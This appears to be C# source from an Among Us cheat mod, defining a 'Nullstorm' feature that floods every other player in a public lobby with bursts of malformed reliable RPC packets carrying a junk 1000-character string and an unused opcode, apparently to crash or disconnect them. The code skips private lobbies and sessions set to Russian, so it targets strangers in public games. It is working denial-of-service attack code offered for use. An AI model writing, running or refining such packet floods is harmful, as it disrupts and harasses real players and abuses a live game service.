using AmongUs.Data;
using AmongUs.Matchmaking;
using Hazel;
using InnerNet;
using UnityEngine;

namespace Nocturne;

internal static class Nullstorm
{
    private const byte UnicastId = 6;
    private const byte BodyId = 2;
    private const byte GarbageOp = 13;
    private const int PayloadLength = 1000;
    private const int BurstsPerTarget = 7;
    private const int PacketsPerBurst = 50;
    private const uint RussianFilter = 8u;

    private static float _nextProbe;
    private static string _reason;

    internal static bool Blocked
    {
        get
        {
            if (Time.unscaledTime >= _nextProbe)
                Probe();
            return _reason != null;
        }
    }

    internal static string Reason
    {
        get
        {
            if (Time.unscaledTime >= _nextProbe)
                Probe();
            return _reason;
        }
    }

    internal static void Trigger()
    {
        string why = Reason;
        if (why != null)
        {
            NocturneToast.Push(NocturneText.T("Нуллшторм", "Nullstorm"), NocturneText.T("недоступно: ", "blocked: ") + why, 2.5f, NocturneNotifyKind.Warning);
            return;
        }

        InnerNetClient net = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;
        if (net == null || me == null || net.GameId == 0)
            return;

        int hits = 0;
        foreach (PlayerControl pc in PlayerControl.AllPlayerControls)
        {
            if (pc == null || pc.Data == null || pc.Data.Disconnected)
                continue;
            if (pc.OwnerId == net.ClientId)
                continue;
            for (int burst = 0; burst < BurstsPerTarget; burst++)
                SendTo(net, pc);
            hits++;
        }

        if (hits > 0)
            NocturneToast.Push(NocturneText.T("Нуллшторм", "Nullstorm"), NocturneText.T($"залито: {hits}", $"stormed: {hits}"), 2.5f, NocturneNotifyKind.Info);
    }

    private static void Probe()
    {
        _nextProbe = Time.unscaledTime + 0.25f;
        if (GameRussian())
        {
            _reason = NocturneText.T("русский язык игры", "russian game language");
            return;
        }
        if (FilterRussian())
        {
            _reason = NocturneText.T("русский фильтр языка", "russian language filter");
            return;
        }

        InnerNetClient net = AmongUsClient.Instance;
        if (LobbyBehaviour.Instance != null && net != null && !net.IsGamePublic)
        {
            _reason = NocturneText.T("приватное лобби", "private lobby");
            return;
        }

        _reason = null;
    }

    private static bool GameRussian()
    {
        if (DataManager.Settings == null || DataManager.Settings.Language == null)
            return false;
        return DataManager.Settings.Language.CurrentLanguage == SupportedLangs.Russian;
    }

    private static bool FilterRussian()
    {
        if (DataManager.Settings == null || DataManager.Settings.Multiplayer == null)
            return false;
        return HasRussian(DataManager.Settings.Multiplayer.ClassicFilterSet)
            || HasRussian(DataManager.Settings.Multiplayer.HnSFilterSet);
    }

    private static bool HasRussian(GameFilterSet set)
    {
        if (set == null || set.Filters == null)
            return false;
        foreach (GameFilter filter in set.Filters)
        {
            if (filter == null || filter.Key != "Language")
                continue;
            ISubFilter sub = filter.SubFilter;
            if (sub == null)
                continue;
            LanguageFilter lf = sub.TryCast<LanguageFilter>();
            return lf != null && (lf.AcceptedValues & RussianFilter) != 0;
        }
        return false;
    }

    private static void SendTo(InnerNetClient net, PlayerControl target)
    {
        int gameId = net.GameId;
        int ownerId = target.OwnerId;
        uint netId = target.NetId;

        for (int i = 0; i < PacketsPerBurst; i++)
        {
            MessageWriter w = MessageWriter.Get(SendOption.Reliable);
            try
            {
                w.StartMessage(UnicastId);
                w.Write(gameId);
                w.WritePacked(ownerId);
                w.StartMessage(BodyId);
                w.WritePacked(netId);
                w.Write(GarbageOp);
                w.Write(new string('A', PayloadLength) + i);
                w.EndMessage();
                w.EndMessage();
                net.SendOrDisconnect(w);
            }
            finally
            {
                w.Recycle();
            }
        }
    }
}
